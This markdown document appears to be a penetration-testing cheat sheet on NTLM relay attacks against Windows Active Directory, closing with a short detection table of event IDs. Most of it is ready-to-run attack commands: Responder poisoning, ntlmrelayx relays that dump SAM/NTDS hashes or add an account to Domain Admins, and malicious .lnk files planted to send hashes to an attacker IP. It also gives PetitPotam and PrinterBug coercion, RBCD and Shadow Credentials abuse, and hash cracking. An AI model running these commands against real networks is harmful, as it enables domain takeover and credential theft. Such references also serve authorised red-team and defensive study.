# NTLM Relay Attacks

NTLM relay captures live NTLM authentication (via LLMNR/NBT-NS/mDNS poisoning, IPv6/WPAD spoofing, or RPC authentication coercion) and forwards it in real time to a target service (SMB, LDAP/LDAPS, MSSQL, RPC, or AD CS HTTP enrollment) without cracking the password.

---

## 1. Preconditions & Signing Enumeration

| Condition | Why It Matters |
|---|---|
| **SMB Signing disabled on target** | Required for relaying to SMB (`C$`, `ADMIN$`, SAM/NTDS dump) |
| **LDAP Signing / Channel Binding disabled** | Required for `HTTP -> LDAP` or `SMB -> LDAP` cross-protocol relay |
| **EPA (Extended Protection for Auth) disabled** | Required for `HTTP -> LDAP/ADCS` relay |
| **Cross-protocol or different host** | `MS08-068` blocks relaying SMB back to the same machine (`SMB -> SMB` self-relay) |
| **Victim privileges** | Relayed session inherits the victim user/machine's permissions on the target |

```bash
# Check SMB signing & generate relay target list
nxc smb <INTERNAL_CIDR> --gen-relay-list unsigned_targets.txt
nmap --script smb2-security-mode -p 445 <INTERNAL_CIDR>

# Check LDAP signing & channel binding
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ldap-checker
python3 LdapRelayScan.py -method BOTH -dc-ip <DC_IP> -u '<USERNAME>' -p '<PASSWORD>'
```

---

## 2. SMB & Multi-Protocol Relay (`impacket-ntlmrelayx`)

### Setup (`Responder` + `ntlmrelayx`)

Disable `SMB` and `HTTP` in `/etc/responder/Responder.conf` (`SMB = Off`, `HTTP = Off`) so `impacket-ntlmrelayx` can bind those ports:

```bash
# Terminal 1: Start Responder poisoning
sudo responder -I <INTERFACE> -dwv

# Terminal 2: Relay to SMB (SAM dump, single command, or interactive shell on 127.0.0.1:11000)
impacket-ntlmrelayx -tf unsigned_targets.txt -smb2support --dump-hashes
impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -c '<COMMAND>'
impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -i
nc 127.0.0.1 11000
```

### Relay Targets & Flags Reference

| Flag | Purpose |
|---|---|
| `-t <TARGET>` / `-tf <FILE>` | Single target (`smb://`, `ldap://`, `ldaps://`, `mssql://`, `rpc://`, `http://`) or target list |
| `-smb2support` | Enable SMBv2 relay support |
| `-i` / `-c "<CMD>"` / `-q "<SQL>"` | Interactive shell / OS command / SQL query |
| `--dump-hashes` / `-l <DIR>` | Dump SAM/NTDS hashes or LDAP domain loot |
| `--no-smb-server` / `--no-http-server` | Disable built-in SMB or HTTP server |
| `-6` / `-wh <HOST>` | Listen on IPv6 and serve WPAD |
| `--escalate-user <USER>` / `--add-user` | Grant DCSync/privileges or create Domain Admin via LDAP |
| `--delegate-access` / `--shadow-credentials` | Configure RBCD or Shadow Credentials via LDAP |
| `--adcs --template <NAME>` | Request certificate from AD CS `/certsrv/` (`ESC8`) |

```bash
# Relay to MSSQL (execute OS commands via xp_cmdshell)
impacket-ntlmrelayx -t mssql://<MSSQL_IP> -smb2support -q "EXEC xp_cmdshell 'whoami'"

# Relay to LDAP interactive shell (get_laps_password, dump, add_user)
impacket-ntlmrelayx -t ldap://<DC_IP> -smb2support -i

# Relay to RPC / WMI
impacket-ntlmrelayx -t rpc://<TARGET_IP> -smb2support -c 'cmd /c whoami'

# Cross-protocol HTTP -> LDAP via mitm6 (IPv6 DNS spoofing + WPAD)
sudo mitm6 -d '<DOMAIN>' -i <INTERFACE>
impacket-ntlmrelayx -6 -t ldap://<DC_IP> -wh fake-wpad.<DOMAIN> -l /tmp/loot --no-smb-server
impacket-ntlmrelayx -t ldaps://<DC_IP> --no-smb-server --escalate-user '<USERNAME>' --add-user '<NEW_USER>' --add-user-to-group 'Domain Admins'
```

---

## 3. Hash Farming & Offline Cracking

```bash
# Passive analysis vs active LLMNR/NBT-NS/mDNS/WPAD poisoning
sudo responder -I <INTERFACE> -A
sudo responder -I <INTERFACE> -dwv
cat /usr/share/responder/logs/SMB-NTLMv2-*.txt

# Drop malicious .lnk / .url / .scf files on writable SMB shares (Responder catches Net-NTLMv2)
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky -o SERVER=<ATTACKER_IP> NAME=important

# Crack captured Net-NTLMv2 (5600) or Net-NTLMv1 (5500)
hashcat -m 5600 <HASHES_FILE> <WORDLIST> -r <RULE_FILE>
hashcat -m 5500 <HASHES_FILE> <WORDLIST>
john --wordlist=<WORDLIST> <HASHES_FILE>
```

---

## 4. Authentication Coercion

Coercion forces a target server or DC to authenticate back to the attacker listener so its machine account (`$`) NTLM authentication can be relayed to LDAP, AD CS, or SMB.

| Technique / Protocol | Tooling | Notes |
|---|---|---|
| **PrinterBug (`MS-RPRN`)** | `SpoolSample.exe`, `dementor.py` | Requires Print Spooler (`nxc smb <TARGET_IP> -M spooler`) |
| **PetitPotam (`MS-EFSRPC`)** | `PetitPotam.py` | Pipes: `lsarpc`, `efsr`, `samr`, `netlogon`, `lsass` (unauth on unpatched DCs) |
| **DFSCoerce (`MS-DFSNM`)** | `DFSCoerce.py` | Authenticated coercion via DFS Namespace |
| **Multi-Protocol Scanner** | `coercer` (`Coercer.py`) | Scans and coerces across RPC protocols (`scan` / `coerce`) |

```bash
# Check Print Spooler RPC interface (spoolss / IRemoteWinspool)
impacket-rpcdump @<TARGET_IP> | grep -iE 'spoolss|IRemoteWinspool'

# Coercer scan & coerce
coercer scan -t <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>'
coercer coerce -l <ATTACKER_IP> -t <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>'

# PetitPotam & DFSCoerce & dementor.py
python3 PetitPotam.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' <ATTACKER_IP> <DC_IP>
python3 PetitPotam.py -pipe lsarpc <ATTACKER_IP> <DC_IP>
python3 DFSCoerce.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' <ATTACKER_IP> <TARGET_IP>
python3 dementor.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' <ATTACKER_IP> <TARGET_IP>
```

```cmd
SpoolSample.exe <TARGET_IP> <ATTACKER_IP>
```

---

## 5. Relay to Kerberos (RBCD, Shadow Credentials, WebDAV) & AD CS (`ESC8`)

### RBCD via NTLM Relay

```bash
# 1. Create controlled computer account (requires MAQ > 0)
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# 2. Relay target machine auth to LDAPS with --delegate-access, then coerce target
impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access --escalate-user '<FAKE_COMPUTER>$' --no-smb-server --no-dump
python3 PetitPotam.py <ATTACKER_IP> <TARGET_IP>

# 3. Request impersonated S4U2Proxy ticket & DCSync / execute
impacket-getST -spn 'cifs/<TARGET_FQDN>' -impersonate Administrator -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
KRB5CCNAME='Administrator@cifs_<TARGET_FQDN>.ccache' impacket-secretsdump -k -no-pass '<TARGET_FQDN>'
```

### Shadow Credentials via NTLM Relay

```bash
impacket-ntlmrelayx -t ldaps://<DC_IP> --shadow-credentials --shadow-target '<TARGET_COMPUTER>$' --no-smb-server --no-dump
python3 PetitPotam.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' <ATTACKER_IP> <TARGET_IP>
certipy auth -pfx '<TARGET_COMPUTER>$.pfx' -dc-ip <DC_IP>
```

### WebClient (WebDAV) HTTP Coercion (Bypasses SMB Signing)

```bash
# Check / start WebClient service and register attacker DNS A record
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M webdav -o ACTION=start
python3 dnstool.py -u '<DOMAIN>\<USERNAME>' -p '<PASSWORD>' -r '<ATTACKER_HOST>' -a add -t A -d <ATTACKER_IP> <DC_IP>
python3 PetitPotam.py '<ATTACKER_HOST>@80/share' <TARGET_IP>
```

### AD CS HTTP Enrollment (`ESC8`)

See [ADCS Relay & CA Server Attacks](adcs-relay-and-ca.md) for the complete `ESC8` / `ESC11` walkthrough (`certipy relay` / `impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController` + `certipy auth` + `impacket-secretsdump`).

---

## 6. Detection — Event ID Reference

| Event ID | Attack / Signal | Where Logged |
|---|---|---|
| `4624` (`Type 3`) / `4625` | Relayed SMB/network logon | Target host |
| `4662` | LDAP object access / DCSync via relay | DC |
| `4648` | Explicit credential logon from coerced machine | Source DC / server |
| `4886` / `4887` | AD CS certificate requested / issued (`ESC8`) | CA server |
| `5136` | `msDS-KeyCredentialLink` or `msDS-AllowedToActOnBehalfOfOtherIdentity` modified | DC |
| `4769` | Golden Ticket / S4U service ticket anomalies | DC |
